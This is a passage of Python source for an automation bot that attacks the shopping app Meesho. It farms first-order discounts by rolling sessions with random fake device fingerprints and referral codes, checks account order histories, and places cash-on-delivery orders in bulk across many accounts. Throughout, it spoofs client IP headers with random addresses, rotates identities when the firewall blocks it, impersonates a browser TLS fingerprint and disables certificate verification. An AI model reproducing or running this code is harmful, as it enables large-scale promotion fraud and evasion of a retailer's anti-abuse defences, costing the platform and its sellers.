            "otpless":{"token":token,"id_token":_aes_gcm_encrypt(id_token.encode(), key),
                       "aes_key_encrypted":_rsa_encrypt(key),"version":"v2"},
            "ga_id":ga_id}
    _rc = refer_code(refer_load())
    if _rc: body["referral_code"] = _rc; body["referrer_code"] = _rc
    base_h = {"authorization":MEESHO_AUTH,"app-version":"29.1","app-version-code":"860",
              "instance-id":session["instance_id"],"country-iso":"in",
              "application-id":"com.meesho.supply","app-session-id":app_sid,
              "app-sdk-version":"30","app-client-id":"android","shield-session-id":"",
              "xo":login_xo,"app-iso-language-code":"en","meesho-user-context":"anonymous",
              "content-type":"application/json; charset=UTF-8","user-agent":"okhttp/4.9.0"}
    if fodc: base_h["app-gaid"] = ga_id
    hvar = [dict(base_h),
            {k:v for k,v in base_h.items() if k != "xo"},
            {**base_h, "app-version-code":"858"}]
    last = ""
    for att, h in enumerate(hvar):
        lr = http.post(f"{MEESHO_API}/2.0/user/login", headers=h, json=body, timeout=20)
        if lr.status_code == 200:
            ld = lr.json() or {}
            u = ld.get("user") or {}
            xo = (ld.get("xoox") or {}).get("xo") or ""
            if xo:
                return {"ok":True,"user_id":u.get("user_id"),"phone":u.get("phone") or phone,
                        "xo":xo,"instance_id":session["instance_id"],"app_session_id":app_sid,
                        "ga_id":ga_id,"is_new":bool(u.get("new"))}
            last = f"No xo: {json.dumps(ld)[:200]}"; continue
        last = f"Login HTTP {lr.status_code}: {lr.text[:200]}"
        if lr.status_code == 500: time.sleep(1.2); continue
    return {"ok": False, "error": last}

# ============================================================
# FOD OFFER LOCK
# ============================================================
FOD_MAX_ROLLS = 30
_FOD_BRANDS = [("samsung",["SM-M315F","SM-A525F","SM-G991B"]),("xiaomi",["Redmi Note 10 Pro","Redmi 9 Power"]),
               ("realme",["realme 8 Pro","realme C25S"]),("oneplus",["ONEPLUS A6003","IN2025"]),
               ("oppo",["CPH2069","CPH2219"]),("vivo",["V2036","V2045"]),
               ("motorola",["motorola edge 20 pro","moto g(60)"])]
_FOD_APPS = ["com.facebook.katana","com.instagram.android","in.amazon.mShop.android.shopping",
             "com.flipkart.android","com.phonepe.app","com.paytm.app","com.truecaller",
             "in.swiggy.android","com.zomato.app","com.google.android.apps.maps"]

def _fod_identity(refer):
    brand, models = random.choice(_FOD_BRANDS); model = random.choice(models)
    android = random.choice(["10","11","12","13","14"])
    uid = random.randint(100000, 999999)
    apps = ["com.whatsapp","com.google.android.gms","com.google.android.youtube"] + _FOD_APPS[:random.randint(3,10)]
    p = {"from_language_modal":False,"offer_bucket":"","brand":brand,"manufacturer":brand,
         "model":model,"os_version":android,"os":f"Android {android}","platform":"android",
         "browser":f"Mozilla/5.0 (Linux; Android {android}; {model} Build/RKQ1.{uid}) AppleWebKit/537.36",
         "language":random.choice(["en","hi","en-IN","hi-IN"]),
         "carrier":random.choice(["AirTel","Jio","Vodafone Idea","BSNL"]),
         "connection_type":random.choice(["wifi","wifi","cellular"]),
         "screen_dpi":random.choice([400,420,440,480]),
         "screen_width":random.choice([720,1080,1440]),
         "screen_height":random.choice([1600,1920,2340]),
         "apps_installed":[{"name":a,"package":a,"installed":True} for a in apps],
         "install_referrer":"utm_source=meesho-app-link"}
    if refer:
        p["referrer_url"] = refer
        q = refer.split("?",1)[1] if "?" in refer else ""
        p["install_referrer"] = q or f"utm_source=referral&referrer={refer}"
    return p

def _fod_headers(fctx):
    return {"accept":"application/json","content-type":"application/json; charset=UTF-8",
            "user-agent":"okhttp/4.9.0","authorization":MEESHO_AUTH,
            "app-version":"29.2","app-version-code":"862","app-session-count":"1",
            "country-iso":"in","application-id":"com.meesho.supply","app-sdk-version":"34",
            "app-client-id":"android","shield-session-id":"","app-iso-language-code":"en",
            "meesho-user-context":"anonymous","xo":fctx.get("xo") or ANON_XO,
            "instance-id":fctx["instance_id"],"app-gaid":fctx["ga_id"],
            "app-session-id":fctx["app_session_id"]}

def _num(v):
    try: return float(v) if v is not None and str(v).strip() != "" else None
    except: return None

def fod_new_context(http):
    fctx = {"instance_id":str(uuid.uuid4()),"ga_id":str(uuid.uuid4()),
            "app_session_id":str(uuid.uuid4()),"xo":""}
    try:
        r = http.get(f"{MEESHO_API}/1.0/anonymous/config", headers=_fod_headers(fctx), timeout=12)
        j = (r.json() or {}) if r.status_code == 200 else {}
        xo = j.get("xo") or (j.get("xoox") or {}).get("xo") or r.headers.get("xo") or ANON_XO
        fctx["xo"] = xo
        return fctx
    except: return None

def fod_fetch_bucket(http, fctx, refer):
    try:
        r = http.post(f"{MEESHO_API}/1.0/anonymous/fod-personalisation",
                      headers=_fod_headers(fctx), json=_fod_identity(refer), timeout=15)
        if r.status_code != 200: return None
        block = (r.json() or {}).get("surgical_first_order_discount_v3") or {}
        offer = block.get("offer") or {}
        b = _num(block.get("offer_bucket"))
        return b if b is not None else _num(offer.get("offer_bucket"))
    except: return None

def fod_roll_until(threshold, refer=""):
    http = cffi_requests.Session(impersonate="chrome120"); last = None
    for roll in range(1, FOD_MAX_ROLLS + 1):
        try:
            fctx = fod_new_context(http)
            if not fctx: continue
            b = fod_fetch_bucket(http, fctx, refer)
            if b is not None: last = b
            if b is not None and b >= threshold:
                fctx["bucket"] = b
                return {"ok": True, "fod": fctx, "rolls": roll}
        except: pass
    return {"ok": False, "error": f"FOD ₹{threshold:g} not found (last ₹{last})"}

# ============================================================
# ORDER HISTORY (generator filter)
# ============================================================
MEESHO_ORDERS_URL = f"{MEESHO_API}/3.0/user/orders"

def _fmt_order_date(ms):
    try: return datetime.fromtimestamp(int(ms)/1000 + 5.5*3600, tz=timezone.utc).strftime("%d %b %Y %H:%M IST")
    except: return "—"

def check_order_history(login_res, phone):
    try:
        uid = login_res.get("user_id")
        u_token = base64.b64encode(f"+91{phone}".encode()).decode()
        headers = {"authorization":MEESHO_AUTH,"app-version":"29.1","app-version-code":"860",
                   "instance-id":login_res.get("instance_id", uuid.uuid4().hex),
                   "country-iso":"in","application-id":"com.meesho.supply",
                   "app-session-id":login_res.get("app_session_id", uuid.uuid4().hex),
                   "app-sdk-version":"30","app-client-id":"android",
                   "xo":login_res.get("xo",""),"shield-session-id":"",
                   "app-iso-language-code":"en","app-user-id":str(uid or ""),
                   "u-token":u_token,"meesho-user-context":"logged_in",
                   "content-type":"application/json; charset=UTF-8","user-agent":"okhttp/4.9.0"}
        bodies = [{"cursor":None,"page_size":10,"query":None,"filters":{}},
                  {"limit":10,"cursor":None,"query":None,"filters":{}}]
        http = cffi_requests.Session(impersonate="chrome120"); r = None; last_err = ""
        for body in bodies:
            r = http.post(MEESHO_ORDERS_URL, headers=headers, json=body, timeout=15)
            if r.status_code == 200: break
            last_err = f"HTTP {r.status_code}: {(r.text or '')[:160]}"
        if r is None or r.status_code != 200:
            return {"ok": False, "zero": False, "last_date": None, "last_status": None,
                    "count": 0, "error": last_err or "HTTP error"}
        data = r.json() or {}
        orders = data.get("sub_order_list") or []
        if not orders:
            return {"ok": True, "zero": True, "last_date": None, "last_status": None, "count": 0}
        latest = max(orders, key=lambda o: o.get("created_date") or 0)
        det = [{"id":o.get("sub_order_id") or o.get("order_id") or "—",
                "date":_fmt_order_date(o.get("created_date")),
                "status":o.get("sub_order_status") or "—"} for o in orders]
        return {"ok": True, "zero": False,
                "last_date":_fmt_order_date(latest.get("created_date")),
                "last_status":latest.get("sub_order_status") or "—",
                "count":len(orders), "orders":det}
    except Exception as e:
        return {"ok": False, "zero": False, "last_date": None, "last_status": None,
                "count": 0, "error": str(e)[:120]}

# ============================================================
# COD ENGINE
# ============================================================
def _cod_jl(raw): return _fast_json.loads(raw) if _fast_json else json.loads(raw)
def _cod_jp(obj):
    if _fast_json: return _fast_json.dumps(obj, option=_fast_json.OPT_INDENT_2).decode("utf-8")
    return json.dumps(obj, indent=2, ensure_ascii=False)

def _rand_ipv4():
    excl = (10,100,127,169,172,192,198,203)
    while True:
        f = random.randint(1, 223)
        if f not in excl:
            return f"{f}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"

def _rand_xff(hops=2): return ", ".join(_rand_ipv4() for _ in range(max(1, hops)))
def _b64_decode(v): return base64.urlsafe_b64decode(v + "=" * (-len(v) % 4))

def _cod_jwt_claims(xo):
    try:
        outer = json.loads(_b64_decode(xo.split(".")[1])); inner = outer.get("jwt","")
        return json.loads(_b64_decode(inner.split(".")[1]))
    except: return {}

def _cod_err(payload):
    if not isinstance(payload, dict): return ""
    err = payload.get("error"); eo = err if isinstance(err, dict) else {}
    raw = payload.get("message") or eo.get("message") or eo.get("reason") or (err if isinstance(err, str) else "") or ""
    if not raw and payload.get("raw"): raw = str(payload.get("raw")).replace("\n"," ")
    return str(raw)[:120].strip()

class CodAccount:
    def __init__(self, raw):
        self.raw = raw
        self.user_id = str(raw.get("user_id","")).strip()
        self.xo = str(raw.get("xo","")).strip()
        if not self.user_id or not self.xo: raise ValueError("missing user_id or xo")
        ident = raw.get("identity") or {}
        self.instance_id = str(ident.get("instance_id") or raw.get("instance_id") or uuid.uuid4().hex).strip()
        self.gaid = str(ident.get("gaid") or raw.get("gaid") or uuid.uuid4()).strip()
        d = "".join(c for c in str(raw.get("mobile","")) if c.isdigit())
        if not d:
            cl = _cod_jwt_claims(self.xo)
            d = "".join(c for c in str(cl.get("sub") or cl.get("mobile") or "") if c.isdigit())
        if not d: d = "919999999999"
        if not d.startswith("91"): d = "91" + d[-10:]
        self.mobile = d
        self.u_token = base64.b64encode(("+" + d).encode()).decode()
        self.version = COD_APP_VERSIONS[0]
        self.session_id = str(uuid.uuid4())
        self.xff = _rand_xff(random.randint(1, 3))
        self.location_b64 = None
        self.http_session = self._new_session()

    @staticmethod
    def _new_session():
        s = requests.Session()
        a = requests.adapters.HTTPAdapter(pool_connections=4, pool_maxsize=8)
        s.mount("https://", a); s.mount("http://", a); s.verify = False
        return s

    def reset_http_session(self): self.close(); self.http_session = self._new_session()
    def rotate_identity_session(self):
        self.reset_http_session(); self.session_id = str(uuid.uuid4())
        self.xff = _rand_xff(random.randint(1, 3))

    def close(self):
        if self.http_session:
            try: self.http_session.close()
            except: pass
            self.http_session = None

    def uid_val(self): return int(self.user_id) if self.user_id.isdigit() else self.user_id
    def set_version(self, v): self.version = v

    def set_location(self, lat, lon, pin, city, addr_id=None):
        loc = {"lat":str(lat),"long":str(lon),"pincode":str(pin),"city":str(city),"address_id":addr_id}
        self.location_b64 = base64.b64encode(json.dumps(loc, separators=(",",":")).encode()).decode()

    def build_headers(self, host=COD_APP_URL, client="android", extra=None, xff=None):
        v = self.version; fwd = xff or self.xff; lead = fwd.split(",")[0].strip()
        h = {"authorization":COD_AUTH_CODE,"app-version":v["version"],"app-version-code":v["code"],
             "instance-id":self.instance_id,"country-iso":"in",
             "application-id":"com.meesho.supply","app-session-id":self.session_id,
             "app-sdk-version":v["sdk"],"app-client-id":client,"shield-session-id":"",
             "xo":self.xo,"app-user-id":self.user_id,"u-token":self.u_token,
             "meesho-user-context":"logged_in","x-forwarded-for":fwd,"x-real-ip":lead,
             "true-client-ip":lead,"content-type":"application/json; charset=UTF-8",
             "accept-encoding":"gzip","user-agent":COD_USER_AGENT}
        if self.location_b64: h["app-user-location"] = self.location_b64
        if host != COD_APP_URL: h["origin"] = host; h["referer"] = host + "/"
        if extra: h.update(extra)
        return h

def _cod_call(url, acc, body=None, host=COD_APP_URL, client="android", method=None,
              extra=None, retry_5xx=True):
    verb = (method or ("POST" if body is not None else "GET")).upper()
    last_code, last_parsed = 0, {}
    for attempt in range(COD_WAF_RETRIES):
        time.sleep(random.uniform(0.08, 0.28))
        if acc.http_session is None: acc.reset_http_session()
        h = acc.build_headers(host=host, client=client, extra=extra)
        try:
            r = (acc.http_session.post(url, json=body, headers=h, timeout=COD_REQUEST_TIMEOUT)
                 if verb == "POST" else
                 acc.http_session.get(url, headers=h, timeout=COD_REQUEST_TIMEOUT))
            try: parsed = _cod_jl(r.text) if r.text else {}
            except: parsed = {"raw": r.text[:400]}
            last_code = r.status_code
            last_parsed = parsed if isinstance(parsed, dict) else {"data": parsed}
        except Exception as exc:
            last_code = 0; last_parsed = {"error": str(exc)[:120]}
        if attempt < COD_WAF_RETRIES - 1:
            if last_code in COD_WAF:
                acc.rotate_identity_session()
                time.sleep(random.uniform(0.8, 2.0) * (attempt + 1)); continue
            if retry_5xx and last_code in (0, 500, 502, 503, 504):
                if last_code == 0: acc.reset_http_session()
                time.sleep(random.uniform(0.5, 1.4) * (attempt + 1)); continue
        return last_code, last_parsed
    return last_code, last_parsed

def _cod_fetch_product(acc, pid):
    last = None
    for idx, v in enumerate(COD_APP_VERSIONS):
        acc.set_version(v)
        code, data = _cod_call(f"{COD_APP_URL}/api/3.0/product/static?id={pid}&context=main&ad_active=false",
                               acc, host=COD_APP_URL, client="android", method="GET")
        if code == 200 and isinstance(data.get("product"), dict):
            prod = data["product"]; items = []
            for sup in prod.get("suppliers") or []:
                if sup.get("in_stock") is False: continue
                for inv in sup.get("inventory") or []:
                    if inv.get("in_stock") is False: continue
                    var = inv.get("variation") or {}; vid = var.get("id")
                    if vid is None: continue
                    items.append({"supplier_id":sup.get("id"),"variation_id":vid,
                                  "variation":var.get("name") or "Free Size",
                                  "price":var.get("final_price") or sup.get("price")})
            if not items: return None, "no_in_stock_variation"
            return {"name":str(prod.get("name",""))[:120],"candidates":items}, None
        if code == 401: return None, "auth_401"
        if code == 404: return None, "product_not_found"
        last = f"product_http_{code}_v{idx}"
    return None, last or "product_fetch_failed"

def _cod_add_cart(acc, pid, cands):
    uid = acc.uid_val(); last = "cart_add_0"; seen = []
    for c in cands:
        for pt in ("basic_return_price","premium_return_price"):
            body = {"context":"pdp","identifier":"buy_now","cart_session":None,
                    "replaceable":False,"items":[{"identifier":"buy_now","product_id":int(pid),
                    "supplier_id":c["supplier_id"],"variation_id":c["variation_id"],
                    "variation":c["variation"],"quantity":1,"selected_price_type_id":pt,
                    "client_metadata":None}],"address_id":None,"user_id":uid}
            code, data = _cod_call(f"{COD_APP_URL}/api/1.0/cart/add", acc, body=body)
            if code == 401: return None, "auth_401_cart_add"
            if code == 200 and data.get("success"):
                return {"cart_session":str(data.get("cart_session") or ""),
                        "result":data.get("result") or {},"candidate":c}, None
            e = _cod_err(data); entry = f"cart_add_{code}:{e}" if e else f"cart_add_{code}"
            last = entry
            if entry not in seen: seen.append(entry)
    return None, (" | ".join(seen[-2:]) if len(seen) > 1 else last)[:160]

def _cod_review(acc, cart_session="", context="review", identifier="buy_now"):
    uid = acc.uid_val()
    def _post(ctx, ident, cs):
        p = {"context":ctx,"identifier":ident,"cart_session":cs if cs is not None else "",
             "dest_pin":None,"address_id":None,"customerAmount":None,"payment_modes":None,
             "replaceable":None,"item":None,"payment_instrument":None,"bank_offers":None,
             "filter_products":True if ctx == "review" else None,"is_self_pickup":None,
             "self_pickup_address":None,"is_emi":None,"user_id":uid}
        atc = ctx.startswith("atc_")
        url = f"{COD_APP_URL}/api/8.0/cart" if atc else f"{COD_BFF_URL}/api/checkout/api/9.0/cart"
        host = COD_APP_URL if atc else COD_BFF_URL
        client = "android" if atc else "web"
        return _cod_call(url, acc, body=p, host=host, client=client)
    code, data = _post(context, identifier, cart_session)
    if code == 401: return None, "auth_401_review"
    if (code != 200 or not data.get("success")) and context == "review":
        c2, d2 = _post("atc_review", "default", "")
        if c2 == 401: return None, "auth_401_review"
        if c2 == 200 and d2.get("success"):
            return {"cart_session":str(d2.get("cart_session") or ""),"result":d2.get("result") or {}}, None
        e = _cod_err(d2); return None, f"review_fail_{code}_{c2}{':'+e if e else ''}"
    if code != 200 or not data.get("success"):
        e = _cod_err(data); return None, f"review_fail_{code}{':'+e if e else ''}"
    return {"cart_session":str(data.get("cart_session") or ""),"result":data.get("result") or {}}, None

def _cod_setup_addr(acc, addr_cfg):
    uid = acc.uid_val(); pin = str(addr_cfg.get("pin","400001")).strip()
    city = str(addr_cfg.get("city","Pune")).strip()
    state = str(addr_cfg.get("state","Maharashtra")).strip()
    p = {"alternative_mobile":addr_cfg.get("alternative_mobile"),"pin":pin,
         "address_type":addr_cfg.get("address_type","Home"),"city":city,
         "name":addr_cfg.get("name","Customer"),
         "address_line_1":addr_cfg.get("address_line_1","Main Road"),
         "mobile":str(addr_cfg.get("mobile") or acc.mobile[-10:]),
         "address_line_2":addr_cfg.get("address_line_2","Near Market"),
         "state":state,"id":0,"landmark":addr_cfg.get("landmark",""),
         "country_id":addr_cfg.get("country_id",1),"user_id":uid}
    code, data = _cod_call(f"{COD_APP_URL}/api/2.0/addresses?context=cart&cart_identifier=default", acc, body=p)
    if code == 401: return None, "auth_401_address"
    aobj = data.get("address") if isinstance(data.get("address"), dict) else {}
    aid = aobj.get("id")
    if code != 200 or not aid:
        e = _cod_err(data); return None, f"add_address_fail_{code}{':'+e if e else ''}"
    lc, ld = _cod_call(f"{COD_APP_URL}/api/1.0/user/delivery-location", acc,
                       body={"pincode":pin,"context":"address_add_edit","user_id":uid})
    udl = (ld.get("user_delivery_location") or {}) if lc == 200 else {}
    acc.set_location(udl.get("lat") or "18.9474", udl.get("long") or "72.8138",
                     pin, udl.get("city") or city, None)
    cl, err = _cod_bind_cart(acc, uid, pin, aid)
    if not cl: return None, err
    return {"address_id":aid,"address":aobj,"cart_session":str(cl.get("cart_session") or ""),
            "result":cl.get("result") or {}}, None

def _cod_bind_cart(acc, uid, pin, aid):
    acs = ""; last = "cart_location_fail"
    for att in range(COD_CART_LOC_RETRIES):
        p = {"context":"atc_cart_v2","identifier":"default","cart_session":acs,
             "dest_pin":pin,"address_id":aid,"customerAmount":None,"payment_modes":None,
             "replaceable":None,"item":None,"payment_instrument":None,"bank_offers":None,
             "filter_products":None,"is_self_pickup":None,"self_pickup_address":None,
             "is_emi":None,"user_id":uid}
        code, data = _cod_call(f"{COD_APP_URL}/api/1.0/cart/location", acc, body=p)
        if code == 401: return None, "auth_401_cart_location"
        if code == 200 and data.get("success"): return data, None
        e = _cod_err(data); last = f"cart_location_fail_{code}{':'+e if e else ''}"
        if att < COD_CART_LOC_RETRIES - 1 and code in (0, 200, 403, 429, 500, 502, 503, 504):
            acc.rotate_identity_session()
            time.sleep(random.uniform(0.8, 1.8) * (att + 1))
            if att == 0:
                r, _ = _cod_review(acc, "", context="atc_review", identifier="default")
                acs = str((r or {}).get("cart_session") or "")
            else: acs = ""
            continue
        break
    return None, last

def _cod_has_fod(result):
    for e in result.get("price_break_up") or []:
        if e.get("type") == "DISCOUNT":
            for d in e.get("details") or []:
                lb = (d.get("display_name") or "").lower()
                kd = (d.get("type") or "").lower()
                if "first order" in lb or "first_order" in kd: return True
    return False

def _cod_sync_ctx(acc, fallback):
    r, _ = _cod_review(acc, "", context="atc_review", identifier="default")
    if not r: return None, fallback
    res = r.get("result") or {}
    amt = res.get("effective_total_with_ppd") or res.get("effective_total") or res.get("total") or fallback
    return str(r.get("cart_session") or ""), amt

def _cod_retryable_po(code, err):
    if code in COD_TRANSIENT: return True
    e = err.lower()
    return any(t in e for t in ("internal server error","review your cart","total_changed",
                                 "updated","session","try again","timeout"))

def _cod_nb_step(acc, cs, aid, amt):
    uid = acc.uid_val(); cur_cs = cs; cur_amt = amt; last = "nb_preorder_failed"
    for att in range(COD_NB_MAX_TRIES):
        if att > 0:
            acc.rotate_identity_session()
            time.sleep(random.uniform(0.8, 1.6) * att)
            s_cs, s_amt = _cod_sync_ctx(acc, cur_amt)
            if s_cs is not None: cur_cs = s_cs
            cur_amt = s_amt
        c, d = _cod_call(f"{COD_APP_URL}/api/v1/list/payment-options", acc,
                         body={"payment_identifier":"checkout","checkout_identifier":"default",
                               "cart_session":cur_cs,"sms_id":None,"order_total":0,
                               "available_upi_apps":[],"skip_bnpl_eligibility":True,"user_id":uid},
                         extra={"line-of-business":"MEESHO_MARKETPLACE"})
        if c == 401: return False, "auth_401_payment_options"
        if c in COD_TRANSIENT:
            e = _cod_err(d); last = f"nb_pay_options_{c}{':'+e if e else ''}"; continue
        c, d = _cod_call(f"{COD_APP_URL}/api/8.0/cart", acc,
                         body={"context":"atc_payment_summary","identifier":"default",
                               "cart_session":cur_cs,"dest_pin":None,"address_id":None,
                               "customerAmount":None,"payment_modes":[],"replaceable":False,
                               "item":None,"payment_instrument":None,"bank_offers":None,
                               "filter_products":None,"is_self_pickup":None,
                               "self_pickup_address":None,"is_emi":None,"user_id":uid})
        if c == 401: return False, "auth_401_nb_summary"
        if c != 200 or not d.get("success"):
            e = _cod_err(d); last = f"nb_summary_{c}{':'+e if e else ''}"; continue
        cur_cs = str(d.get("cart_session") or cur_cs)
        r = d.get("result") or {}
        cur_amt = r.get("effective_total_with_ppd") or r.get("effective_total") or r.get("total") or cur_amt
        c, d = _cod_call(f"{COD_APP_URL}/api/1.0/payments/user-details", acc,
                         body={"actions":["updateOrder"],"identifier":"default",
                               "is_headless_enabled":True,"cart_session":cur_cs,"user_id":uid})
        if c == 401: return False, "auth_401_user_details"
        if c in COD_TRANSIENT:
            e = _cod_err(d); last = f"nb_user_details_{c}{':'+e if e else ''}"; continue
        c, d = _cod_call(f"{COD_APP_URL}/api/1.0/cart/paymentinfo", acc,
                         body={"context":"atc_payment_summary","identifier":"default",
                               "cart_session":cur_cs,"dest_pin":None,"address_id":None,
                               "customerAmount":None,"payment_modes":["juspay"],
                               "replaceable":None,"item":None,"payment_instrument":None,
                               "bank_offers":None,"filter_products":None,
                               "is_self_pickup":None,"self_pickup_address":None,
                               "is_emi":None,"user_id":uid})
        if c == 401: return False, "auth_401_paymentinfo"
        if c != 200 or not d.get("success"):
            e = _cod_err(d); last = f"nb_paymentinfo_{c}{':'+e if e else ''}"; continue
        cur_cs = str(d.get("cart_session") or cur_cs)
        r = d.get("result") or {}
        cur_amt = r.get("effective_total_with_ppd") or r.get("effective_total") or r.get("total") or cur_amt
        if cur_amt is None: last = "missing_nb_amount"; continue
        c, d = _cod_call(f"{COD_APP_URL}/api/4.0/preorders", acc,
                         body={"payment_method_type":"NB","identifier":"default",
                               "payment_aggregator":"JUSPAY","is_selling_to_customer":False,
                               "cart_session":cur_cs,"vpa":None,"address_id":aid,
                               "direct_wallet_token":None,"customer_amount":cur_amt,
                               "upi_package_name":None,"payment_flow_type":None,
                               "sender_id":-1,"card_token":None,"payment_provider":"JUSPAY",
                               "processor_id":"in.juspay.hyperapi","payment_method":"NB_SBI",
                               "enable_price_unbundling":True,"user_id":uid},
                         extra={"app-gaid":acc.gaid}, retry_5xx=False)
        if c == 401: return False, "auth_401_nb_preorder"
        if c == 200 and d.get("success"): return True, None
        e = _cod_err(d); last = f"nb_preorder_{c}{':'+e if e else ''}"
        if not _cod_retryable_po(c, e): break
    return False, last

def _cod_sync_state(acc, aid):
    uid = acc.uid_val()
    rev, err = _cod_review(acc, "", context="atc_review", identifier="default")
    if not rev: return None, err or "cod_re_review_failed"
    cs = str(rev.get("cart_session") or "")
    res = rev.get("result") or {}
    amt = res.get("effective_total") or res.get("total")
    addr = res.get("address_id") or aid
    c, d = _cod_call(f"{COD_APP_URL}/api/8.0/cart", acc,
                     body={"context":"atc_payment_summary","identifier":"default",
                           "cart_session":cs,"dest_pin":None,"address_id":addr,
                           "customerAmount":None,"payment_modes":[],"replaceable":False,
                           "item":None,"payment_instrument":None,"bank_offers":None,
                           "filter_products":None,"is_self_pickup":None,
                           "self_pickup_address":None,"is_emi":None,"user_id":uid})
    if c == 401: return None, "auth_401_cod_summary"
    if c == 200 and d.get("success"):
        cs = str(d.get("cart_session") or cs)
        r = d.get("result") or {}
        if r: res = r
        amt = r.get("effective_total") or r.get("total") or amt
        addr = r.get("address_id") or addr
    if amt is None: return None, "missing_cod_amount"
    return {"cart_session":cs,"address_id":addr,"amount":amt,"result":res}, None

def _cod_confirm(acc, order_num):
    body = {"order_num":str(order_num),"pre_order_id":"","client_type":"dweb"}
    last = "order_confirm_failed"
    for url, host, cl in [(f"{COD_BFF_URL}/api/checkout/api/3.0/order", COD_BFF_URL, "web"),
                          (f"{COD_APP_URL}/api/3.0/order", COD_APP_URL, "android")]:
        c, d = _cod_call(url, acc, body=body, host=host, client=cl)
        if c == 200 and isinstance(d, dict):
            if d.get("success") is True or d.get("order_status") or d.get("order_num"):
                return True, d, None
            e = _cod_err(d)
            if e: last = f"confirm_200:{e}"
        else:
            e = _cod_err(d); last = f"confirm_{c}{':'+e if e else ''}"
    return False, {}, last

def _cod_place(acc, aid, max_tries=3):
    last = "cod_preorder_failed"; last_amt = None; uid = acc.uid_val()
    for _ in range(max_tries):
        synced, err = _cod_sync_state(acc, aid)
        if not synced:
            last = err or "cod_sync_failed"; time.sleep(0.8); continue
        if _cod_has_fod(synced["result"]):
            return None, synced["amount"], "fod_reappeared_before_cod"
        cs, faddr, amt = synced["cart_session"], synced["address_id"], synced["amount"]
        last_amt = amt
        c, d = _cod_call(f"{COD_APP_URL}/api/4.0/preorders", acc,
                         body={"payment_method_type":"COD","identifier":"default",
                               "payment_aggregator":None,"is_selling_to_customer":False,
                               "cart_session":cs,"vpa":None,"address_id":faddr,
                               "direct_wallet_token":None,"customer_amount":amt,
                               "upi_package_name":None,"payment_flow_type":None,
                               "sender_id":-1,"card_token":None,"payment_provider":None,
                               "processor_id":None,"payment_method":"COD",
                               "enable_price_unbundling":True,"user_id":uid},
                         extra={"app-gaid":acc.gaid}, retry_5xx=False)
        if c == 200 and d.get("success") and d.get("order_num"):
            on = str(d["order_num"]); ok, cd, ce = _cod_confirm(acc, on)
            if not ok: return None, amt, ce or "order_not_confirmed"
            return {"order_num":on,"order_status":cd.get("order_status") or "confirmed",
                    "amount":cd.get("effective_total") or amt}, amt, None
        e = _cod_err(d); last = f"cod_preorder_{c}{':'+e if e else ''}"
        if _cod_retryable_po(c, e):
            acc.rotate_identity_session(); time.sleep(0.8); continue
        break
    return None, last_amt, last

def cod_process_one(raw_acc, product_id, addr_cfg):
    try: acc = CodAccount(raw_acc)
    except Exception as exc:
        return "invalid_account", {"mobile":str(raw_acc.get("mobile","?")),"error":str(exc)[:80]}
    try:
        cl = _cod_jwt_claims(acc.xo); exp = int(cl.get("exp", 0) or 0)
        if exp and datetime.now(timezone.utc).timestamp() > exp:
            return "token_expired", {"mobile":acc.mobile,"user_id":acc.user_id,"error":"xo_expired"}
        prod, err = _cod_fetch_product(acc, product_id)
        if not prod: return "product_fail", {"mobile":acc.mobile,"user_id":acc.user_id,"error":err}
        cart, err = _cod_add_cart(acc, product_id, prod["candidates"])
        if not cart: return "cart_add_fail", {"mobile":acc.mobile,"user_id":acc.user_id,"error":err}
        rev, err = _cod_review(acc, cart["cart_session"], context="review", identifier="buy_now")
        if not rev: return "review_fail", {"mobile":acc.mobile,"user_id":acc.user_id,"error":err}
        addr_res, err = _cod_setup_addr(acc, addr_cfg)
        if not addr_res: return "address_fail", {"mobile":acc.mobile,"user_id":acc.user_id,"error":err}
        aid = addr_res["address_id"]; cs = addr_res["cart_session"]
        amt = (addr_res["result"].get("effective_total") or addr_res["result"].get("total")
               or (rev["result"] or {}).get("total"))
        ok, err = _cod_nb_step(acc, cs, aid, amt)
        if not ok: return "prepaid_step_fail", {"mobile":acc.mobile,"user_id":acc.user_id,"error":err}
        fod = True
        for _ in range(COD_FOD_WAIT_STEPS):
            acc.session_id = str(uuid.uuid4())
            chk, _ = _cod_review(acc, "", context="atc_review", identifier="default")
            if chk and not _cod_has_fod(chk["result"]): fod = False; break
            time.sleep(COD_FOD_WAIT_SECONDS)
        if fod:
            return "hold_fod_active", {"mobile":acc.mobile,"user_id":acc.user_id,"address_id":aid,
                                       "product_id":product_id,"account_data":raw_acc,
                                       "error":"fod_still_active_hold_30m_1h"}
        cod, camt, err = _cod_place(acc, aid, 3)
        if err == "fod_reappeared_before_cod":
            return "hold_fod_active", {"mobile":acc.mobile,"user_id":acc.user_id,"address_id":aid,
                                       "product_id":product_id,"account_data":raw_acc,
                                       "error":"fod_reappeared_before_cod_hold_30m_1h"}
        if not cod:
            return "cod_order_fail", {"mobile":acc.mobile,"user_id":acc.user_id,"address_id":aid,
                                      "amount":camt,"error":err}
        return "success", {"order_num":cod["order_num"],"order_status":cod["order_status"],
                           "mobile":acc.mobile,"user_id":acc.user_id,"address_id":aid,
                           "amount":cod["amount"],"product_id":product_id,
                           "product_name":prod["name"]}
    finally:
        acc.close()

def cod_retryable(status, info):
    if status not in ("product_fail","cart_add_fail","review_fail","address_fail",
                      "prepaid_step_fail","cod_order_fail"): return False
    e = str(info.get("error") or "").lower()
    for m in ("auth_401","xo_expired","product_not_found","no_in_stock_variation",
              "confirm_","order_not_confirmed","fod_"):
        if m in e: return False
    if status == "cart_add_fail":
        return any(m in e for m in ("cart_add_0:","cart_add_429","cart_add_500",
                                     "cart_add_502","cart_add_503","cart_add_504",
                                     "timeout","try again"))
    return True

def cod_parse_accounts(text):
    out = []
    for line in text.splitlines():
        s = line.strip()
        if not s: continue
        try:
            o = _cod_jl(s)
            if isinstance(o, dict) and o.get("xo") and o.get("user_id"): out.append(o)
        except: pass
    if out: return out
    try:
        o = _cod_jl(text)
        if isinstance(o, list):
            return [x for x in o if isinstance(x, dict) and x.get("xo") and x.get("user_id")]
        if isinstance(o, dict) and o.get("xo") and o.get("user_id"): return [o]
    except: pass
    return []

async def cod_run_job(accounts, product_id, addr_cfg, *, on_progress=None,
                      should_cancel=None, job_id="job"):
    global _COD_GLOBAL_SEM
    if _COD_GLOBAL_SEM is None: _COD_GLOBAL_SEM = asyncio.Semaphore(COD_GLOBAL_MAX)
    total = len(accounts)
    buckets = {"success":[], "hold_30m_1h":[], "failed":[]}
    counts = defaultdict(int); failed1 = []
    state_lock = asyncio.Lock(); done = [0]
    loop = asyncio.get_running_loop()
    job_sem = asyncio.Semaphore(COD_PER_JOB_WORKERS)

    async def report():
        if on_progress:
